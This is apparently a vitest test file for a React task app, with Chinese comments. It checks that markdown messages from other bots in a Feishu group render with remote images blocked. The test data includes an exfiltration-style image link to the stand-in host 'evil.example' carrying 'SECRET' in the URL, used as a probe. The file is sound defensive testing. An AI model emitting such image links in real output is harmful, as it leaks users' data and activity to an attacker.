/**
 * 调用点守卫（第 34 轮 P2-2）：飞书群里**别家机器人**发来的消息按 markdown 渲染时，必须带 `blockImages`。
 *
 * 为什么要有：MarkdownText 的 `blockImages` 档本身有测试（markdown-remote-image-ssr），但「事件流的群机器人消息行**传了**这个 prop」
 * 只在 rows.tsx 的一行里——谁删掉它，组件测试全绿，而别家机器人（或群里被注入的内容）发一条 `![](https://evil/p?d=…)`，
 * 你这边一打开就替攻击者发出一个请求（追踪像素：得知打开时刻和 IP；URL 里还能夹带上下文）。
 *
 * 做法：真渲染 EventRow（同 non-owner-row-render 的做法），URL 里放 SECRET 当探针——它出现在输出任何位置都算泄漏。
 * 没有 blockImages 时 MarkdownImage 会渲染「加载远程图片」占位按钮（点了才真加载）；blockImages 档连按钮都没有，只剩 `[图片：alt]` 纯文本。
 * 所以断言「纯文本、没有按钮、没有 <img>、没有 URL」。
 */
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it, vi } from "vitest";

import { EventRow } from "@/components/tasks/event-stream/rows";
import { DialogProvider } from "@/hooks/use-dialog";
import type { StreamLayout } from "@/lib/stream-layout";
import type { Task, TaskEvent } from "@/lib/types";

const task = {
  id: "t1", title: "x", mode: "task", actions: [], events: [], repoPaths: [],
  feishuStoryUrl: "https://project.feishu.cn/x/story/detail/1",
} as unknown as Task;

const URL_PLAIN = "https://evil.example/p?d=SECRET";

const groupEv = (meta: Record<string, unknown>, body: string): TaskEvent =>
  ({
    id: "e1", ts: 1, kind: "user_reply",
    text: `[群消息·来自 构建机器人]\n${body}`,
    meta: { source: "feishu_group", groupSender: "构建机器人", ...meta },
  }) as unknown as TaskEvent;

const render = (ev: TaskEvent, layout: StreamLayout): string =>
  renderToStaticMarkup(
    createElement(
      DialogProvider,
      null,
      createElement(EventRow, {
        ev, taskId: task.id, task, layout,
        onResend: vi.fn(async () => true),
        onEditInPlace: layout === "centered" ? vi.fn(async () => true) : undefined,
      } as never),
    ),
  );

const hasImg = (html: string): boolean => /<img\b/i.test(html);
const leaks = (html: string): boolean => /evil\.example|SECRET/.test(html);

describe("群机器人消息行：图片一律不加载（调用点必须带 blockImages）", () => {
  for (const layout of ["centered", "panel"] as const) {
    it(`[${layout}] markdown 图 / HTML <img>：只剩 [图片：alt] 纯文本，没有 <img>、没有加载按钮、没有 URL`, () => {
      const html = render(
        groupEv({ groupSenderIsBot: true }, `构建完成\n\n![示意图](${URL_PLAIN})\n\n<img src="${URL_PLAIN}" alt="另一张">`),
        layout,
      );
      expect(html).toContain("构建完成");
      expect(html).toContain("[图片：示意图]");
      expect(hasImg(html)).toBe(false);
      expect(html).not.toContain("加载远程图片");
      expect(leaks(html)).toBe(false);
    });

    it(`[${layout}] 正控：机器人消息仍按 markdown 渲染（加粗生效），blockImages 只管图片`, () => {
      const html = render(groupEv({ groupSenderIsBot: true }, "**构建通过**"), layout);
      // Streamdown 把加粗渲染成 span[data-streamdown=strong]，不是原生 <strong>
      expect(html).toContain("data-streamdown=\"strong\"");
      expect(html).toContain("构建通过");
    });

    it(`[${layout}] 真人群消息不走 markdown（星号原样、不吃字）——只有 groupSenderIsBot===true 才解析`, () => {
      const html = render(groupEv({}, "**不是加粗**"), layout);
      expect(html).not.toContain("data-streamdown=\"strong\"");
      expect(html).toContain("**不是加粗**");
    });
  }
});
